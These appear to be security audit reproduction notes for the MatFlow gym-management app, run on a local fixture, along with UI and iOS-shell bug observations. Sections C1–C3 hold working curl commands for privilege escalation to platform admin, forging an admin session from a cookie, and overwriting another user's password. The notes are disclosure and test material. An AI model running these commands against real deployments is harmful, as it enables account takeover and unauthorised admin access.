# Reproductions (local synthetic instance, 2026-11-08)

All commands ran against `http://localhost:3000` serving the E2E fixture database
(`matflow_e2e` on a disposable local Postgres). Fixture identities are synthetic
(`@e2e.matflow.test`). Attacker rows were deleted and the fixture password restored
afterwards by re-running `e2e/helpers/seed.ts`. These should become regression tests.

## C1: platform admin by student sign-up

```bash
curl -s -c c1.jar -X POST http://localhost:3000/api/auth/student-signup \
  -H "Content-Type: application/json" \
  -d '{"firstName":"Mal","lastName":"Lory","email":"<address in PLATFORM_ADMIN_EMAILS>","password":"hunter22","role":"student"}'
curl -s -b c1.jar -o /dev/null -w "%{http_code}\n" http://localhost:3000/platform      # 200
curl -s -b c1.jar http://localhost:3000/api/auth/session                                   # "isPlatformAdmin":true
```

## C2: admin session minted from a client cookie

```bash
curl -s -c c2.jar -b "matflow-session=x; view_gym_origin=<any owner or member email>" \
  -X POST http://localhost:3000/api/platform/impersonate/exit                               # {"success":true}
curl -s -b c2.jar http://localhost:3000/api/auth/session                                   # role "admin" for that email's gym
```

Production (read-only, no state change): the same route answers an unauthenticated POST with
`400 {"error":"No origin recorded"}`, so it processes the client cookie with no session check.

## C3: invite link overwrites an existing student's password

```bash
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://localhost:3000/api/auth/join \
  -H "Content-Type: application/json" \
  -d '{"firstName":"X","lastName":"Y","email":"<existing student email>","password":"Hijacked-123","gymSlug":"<any gym slug>"}'   # 201
# login with Hijacked-123 -> 200; login with the original password -> 401
```

## H2: cron routes blocked by middleware

```bash
curl -s -o /dev/null -w "%{http_code} -> %{redirect_url}\n" -H "Authorization: Bearer x" \
  http://localhost:3000/api/cron/trial-expiring                                            # 307 -> /sign-in
# Production returns the same 307 to https://app.mymatflow.com/sign-in.
```

## UI observations (browser pane, trial owner)

- `/app/billing` shows the red "Trial Expired" banner for about two seconds before the session
  loads, then "Free Trial Active, 5 days remaining".
- Every page load renders the sidebar with only "Dashboard" and the academy name "MatFlow"
  until `/api/auth/session` returns.
- `/app/members` at 1024px: the table (872px) is wider than its wrapper (734px); View /
  Deactivate / Remove are clipped. The owner's own row carries Deactivate and Remove.
- `/kiosk/<slug>` renders a six-digit keypad; no code can be valid because nothing writes
  `Member.checkinCode`.
- `/app/billing` Subscribe with no Stripe key: "Billing is temporarily unavailable. Please try
  again in a moment." with no support contact.

## Native shell (iPhone 17 Pro simulator, shell pointed at the dev server)

- Push permission alert appears over the landing screen on first launch; after "Don't Allow",
  every later launch opens with an "Open Settings" alert before content.
- After sign-in (keyboard) and again after More -> BJJ Clock (no keyboard), the header rendered
  under the status bar and the tab bar moved off screen until relaunch.
- First launch showed a black screen for about 40 seconds before the first layer commit.
